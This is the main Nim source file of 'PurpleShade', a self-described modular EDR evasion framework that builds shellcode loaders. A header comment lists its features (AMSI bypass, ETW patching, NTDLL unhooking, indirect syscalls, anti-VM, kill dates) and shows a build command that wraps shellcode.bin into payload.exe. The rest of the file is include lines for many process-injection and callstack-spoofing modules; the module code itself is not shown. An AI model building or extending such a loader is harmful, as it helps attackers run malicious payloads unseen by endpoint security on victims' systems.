##[
  PurpleShade - Modular EDR Evasion Framework

  This is the main orchestrator file that includes all modules.
  For single-file distribution, use purpleshade_single.nim (auto-generated).

  ONE file that acts as:
  1. Builder tool (default) - Creates payloads
  2. Payload loader (when compiled with -d:LOADER)

  Usage as Builder:
    nim c -d:release purpleshade.nim
    ./purpleshade build -i shellcode.bin -o payload.exe --domain CORP

  Usage as Loader:
    (Generated automatically by builder)

  Features (all optional via compile-time flags):
  - Indirect syscalls (Hell's Gate + Halo's Gate)
  - AMSI bypass
  - ETW patching
  - NTDLL unhooking
  - API hammering
  - Anti-debug
  - Anti-VM
  - Guardrails (enabled when --domain/--username/--hostname set)
  - Kill dates
]##

import winim/lean
import std/[base64, strformat, strutils, os, times, random, tables, osproc, parseutils]

# Import crypto (needed for both loader and builder)
import nimcrypto

#═══════════════════════════════════════════════════════════════
# MODULE INCLUDES (in dependency order)
#═══════════════════════════════════════════════════════════════

# String encryption (must be first - term-rewriting macro intercepts all string literals)
include "evasion/string_encrypt.nim"

# Core definitions - always included
include "core/types.nim"
include "core/constants.nim"

# Process/Thread types for injection
include "injection/process_types.nim"

# Call stack spoofing - conditional on USE_STACK_SPOOF (MUST come before definitions.nim)
include "syscalls/stack_moonwalk.nim"

# Syscall implementations - conditional on USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS
include "syscalls/definitions.nim"

# Exception dispatcher - conditional on USE_EXCEPTION_DISPATCHER
include "syscalls/exception_dispatcher.nim"

# Callback-based execution - conditional on USE_ENUM_MONITORS/FONTS/LOCALES
include "injection/callbacks.nim"

# Deep callback chaining - conditional on USE_CALLBACK_CHAIN
include "injection/callback_chain.nim"

# Callstack spoofing primitives - needed by tail-call chain (FFI to original assembly)
include "evasion/callstack_spoof_ffi.nim"

# Tail-call chain execution - conditional on USE_TAIL_CALL_CHAIN
include "injection/tail_call_chain.nim"

# Threadless injection - conditional on USE_THREADLESS
include "injection/threadless.nim"

# API Hashing - runtime API resolution for clean IAT (MUST come before evasion)
include "core/api_hashing/hash_resolver.nim"
include "core/api_hashing/hash_constants.nim"
include "core/api_hashing/hash_types.nim"
include "core/api_hashing/hash_init.nim"

# Evasion techniques - each conditional on their own flags
include "evasion/all_evasion.nim"

# Crypto functions - conditional on encryption flags
include "crypto/all_crypto.nim"
include "crypto/carokann_inline.nim"

# Injection techniques - each conditional on their own flags
include "injection/process_hollowing.nim"
include "injection/module_stomping.nim"
include "injection/fibers.nim"
include "injection/carokann_wth.nim"
include "injection/poolparty.nim"
include "injection/carokann_poolparty.nim"

# Early Cascade injection (Shim Engine callback hijack)
include "injection/earlycascade.nim"

# Thread Name-Calling injection (thread naming write primitive)
include "injection/threadnamecalling.nim"

# Transacted Hollowing (NTFS transaction section mapping)
include "injection/transacted_hollowing.nim"

# Early Bird APC injection (pre-EDR APC queue on suspended thread)
include "injection/earlybird.nim"

# Loader mode - main payload execution
include "loader/execution.nim"

# Builder mode - CLI and payload generation
include "builder/all_builder.nim"

# Entry points - DLL exports and main()
include "entry/dll_exports.nim"
include "entry/main.nim"
